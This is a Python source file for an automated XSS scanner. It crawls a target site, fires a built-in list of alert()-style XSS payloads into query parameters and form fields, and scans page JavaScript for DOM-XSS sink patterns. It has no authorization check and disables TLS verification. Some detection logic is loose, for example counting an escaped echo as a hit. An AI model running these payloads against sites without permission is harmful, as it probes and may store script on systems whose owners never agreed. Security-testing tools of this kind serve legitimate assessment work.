import sys
import json
import os
import time
import random
import re
import string
from crawler import SiteCrawler
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "'\"><script>alert('XSS')</script>",
    "<iframe src=\"javascript:alert('XSS');\">",
    
    "<body onload=alert('XSS')>",
    "<div onmouseover=\"alert('XSS')\">Hover</div>",
    "<marquee onstart=alert('XSS')>XSS</marquee>",
    
    "<style>@keyframes x{}</style><span style=\"animation-name:x\" onanimationstart=\"alert('XSS')\"></span>",
    "<link rel=stylesheet href=\"javascript:alert('XSS')\">",
    
    "<script>eval('al'+'ert(\"XSS\")')</script>",
    "<img src=x:expression(alert('XSS'))>",
    
    "\" onfocus=\"alert('XSS')\" autofocus=\"",
    "<object data=\"javascript:alert('XSS')\">",
    "<embed src=\"javascript:alert('XSS')\">"
]

DOM_XSS_PATTERNS = [
    r"document\.write\s*\([^)]*[\"\']?\$?\{?[^)]*user[^)]*",
    r"innerHTML\s*=\s*[^;]*[\"\']?\$?\{?[^;]*user[^;]*",
    r"eval\s*\([^)]*[\"\']?\$?\{?[^)]*user[^)]*",
    r"setTimeout\s*\([^)]*[\"\']?\$?\{?[^)]*user[^)]*",
    r"setInterval\s*\([^)]*[\"\']?\$?\{?[^)]*user[^)]*",
    r"\.outerHTML\s*=\s*[^;]*[\"\']?\$?\{?[^;]*user[^;]*",
    r"location\.(hash|href|pathname|search)\s*=\s*[^;]*[\"\']?\$?\{?[^;]*user[^;]*"
]

class XSSScanner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.results = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8'
        })
        self.session.verify = False
        self.requests_made = 0
        self.start_time = time.time()
        self.vulnerable_params = set()

    def check_protections(self, response):
        self.requests_made += 1
        protections = []
        headers = response.headers
        
        if 'X-XSS-Protection' in headers:
            protections.append(f"X-XSS-Protection: {headers['X-XSS-Protection']}")
        if 'Content-Security-Policy' in headers:
            protections.append(f"CSP: {headers['Content-Security-Policy']}")
        
        return protections

    def is_payload_reflected(self, response, payload):
        """Enhanced payload detection with context awareness"""
        text = response.text
        
        if payload in text:
            return True
        
        sanitized = payload.replace("<", "&lt;").replace(">", "&gt;")
        if sanitized in text:
            return True
            
        if any(re.search(pattern, text) for pattern in DOM_XSS_PATTERNS):
            return True
            
        return False

    def get_reflection_context(self, text, payload):
        """Determine where the payload appears in the response"""
        if payload in text:
            pos = text.find(payload)
            preceding = text[max(0, pos-20):pos]
            
            if preceding.strip().endswith("<script>"):
                return "script_block"
            elif any(preceding.strip().endswith(c) for c in ["=\"", "='", "=\""]):
                return "attribute_value"
            elif any(preceding.strip().endswith(c) for c in ["(", "[", "{"]):
                return "javascript_context"
            else:
                return "html_body"
        return "not_reflected"

    def test_reflected_xss(self, url):
        try:
            parsed = urlparse(url)
            query_params = parse_qs(parsed.query)
            
            if not query_params:
                return None
            
            vulnerable_params = []
            
            for param in query_params:
                for payload in XSS_PAYLOADS:
                    modified_params = query_params.copy()
                    modified_params[param] = [payload]
                    
                    modified_query = urlencode(modified_params, doseq=True)
                    test_url = parsed._replace(query=modified_query).geturl()
                    
                    response = self.session.get(test_url, timeout=10)
                    self.requests_made += 1
                    
                    if self.is_payload_reflected(response, payload):
                        vulnerable_params.append({
                            'parameter': param,
                            'payload': payload,
                            'response_snippet': self.get_snippet(response.text, payload),
                            'context_type': self.get_reflection_context(response.text, payload)
                        })
                        break
            
            if vulnerable_params:
                return {
                    'url': url,
                    'type': 'Reflected XSS',
                    'method': 'GET',
                    'vulnerable_parameters': vulnerable_params,
                    'protections': self.check_protections(response)
                }
            
        except Exception as e:
            print(f"Error testing reflected XSS on {url}: {str(e)}")
        
        return None

    def test_stored_xss(self, form, url):
        try:
            form_method = form.get('method', 'GET').upper()
            form_action = form.get('action', '')
            form_url = urljoin(url, form_action) if form_action else url
            
            inputs = form.find_all('input')
            textareas = form.find_all('textarea')
            selects = form.find_all('select')
            all_fields = inputs + textareas + selects
            
            if not all_fields:
                return None
            
            form_data = {}
            for field in all_fields:
                name = field.get('name')
                if not name:
                    continue
                
                field_type = field.get('type', 'text').lower()
                if field_type in ['submit', 'button', 'image']:
                    continue
                
                payload = random.choice(XSS_PAYLOADS)
                form_data[name] = payload
            
            if not form_data:
                return None
            
            if form_method == 'GET':
                response = self.session.get(form_url, params=form_data, timeout=10)
            else:
                response = self.session.post(form_url, data=form_data, timeout=10)
            
            self.requests_made += 1
            
            vulnerable_fields = []
            for name, payload in form_data.items():
                if self.is_payload_reflected(response, payload):
                    vulnerable_fields.append({
                        'name': name,
                        'payload': payload,
                        'context_type': self.get_reflection_context(response.text, payload)
                    })
            
            if vulnerable_fields:
                return {
                    'url': form_url,
                    'type': 'Stored XSS',
                    'method': form_method,
                    'vulnerable_fields': vulnerable_fields,
                    'protections': self.check_protections(response)
                }
            
        except Exception as e:
            print(f"Error testing stored XSS on form at {url}: {str(e)}")
        
        return None

    def scan_for_dom_xss(self, text, url):
        """Scan JavaScript code for DOM-based XSS patterns"""
        results = []
        for pattern in DOM_XSS_PATTERNS:
            if re.search(pattern, text, re.IGNORECASE):
                snippet = self.get_snippet(text, pattern.split(r'[')[0])
                results.append({
                    'url': url,
                    'type': 'Potential DOM XSS',
                    'pattern': pattern,
                    'context': 'JavaScript code',
                    'severity': 'High',
                    'snippet': snippet
                })
        return results

    def get_snippet(self, text, pattern, context=100):
        """Get surrounding text for a pattern"""
        if isinstance(pattern, str):
            pos = text.find(pattern)
            if pos == -1:
                match = re.search(pattern, text)
                if not match:
                    return "Pattern not found in response"
                pos = match.start()
            start = max(0, pos - context)
            end = min(len(text), pos + len(pattern) + context)
            return text[start:end]
        return "Invalid pattern"

    def scan_page(self, url):
        try:
            print(f"Scanning URL for XSS: {url}")
            
            reflected_result = self.test_reflected_xss(url)
            if reflected_result:
                self.results.append(reflected_result)
                print(f"Reflected XSS found at {url}")
            
            response = self.session.get(url, timeout=10)
            self.requests_made += 1
            soup = BeautifulSoup(response.text, 'html.parser')
            
            for form in soup.find_all('form'):
                stored_result = self.test_stored_xss(form, url)
                if stored_result:
                    self.results.append(stored_result)
                    print(f"Stored XSS found in form at {url}")
            
            dom_results = self.scan_for_dom_xss(response.text, url)
            if dom_results:
                self.results.extend(dom_results)
                print(f"DOM XSS patterns found at {url}")
        
        except Exception as e:
            print(f"Error scanning {url} for XSS: {str(e)}")

    def generate_report(self):
        report_id = f"xss_{int(time.time())}"
        scan_duration = time.time() - self.start_time
        
        report_data = {
            'scan_id': report_id,
            'target_url': self.target_url,
            'timestamp': time.time(),
            'vulnerabilities': self.results,
            'scan_type': 'XSS',
            'summary': {
                'total_pages_scanned': len(self.results),
                'reflected_xss': len([r for r in self.results if r['type'] == 'Reflected XSS']),
                'stored_xss': len([r for r in self.results if r['type'] == 'Stored XSS']),
                'dom_xss': len([r for r in self.results if 'DOM XSS' in r['type']]),
                'requests_made': self.requests_made,
                'scan_duration': round(scan_duration, 2)
            }
        }
        
        os.makedirs('reports', exist_ok=True)
        report_path = os.path.join('reports', f'{report_id}.json')
        
        with open(report_path, 'w') as f:
            json.dump(report_data, f, indent=2)
        
        print(f"REPORT_GENERATED:{report_id}")
        return report_id

def main(target_url):
    print(f"Starting XSS scan for {target_url}")
    
    crawler = SiteCrawler(target_url)
    crawler.crawl(target_url, depth=2)
    
    scanner = XSSScanner(target_url)
    for url in crawler.links:
        scanner.scan_page(url)
    
    report_id = scanner.generate_report()
    return report_id

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python xss.py <target_url>")
        sys.exit(1)
    main(sys.argv[1])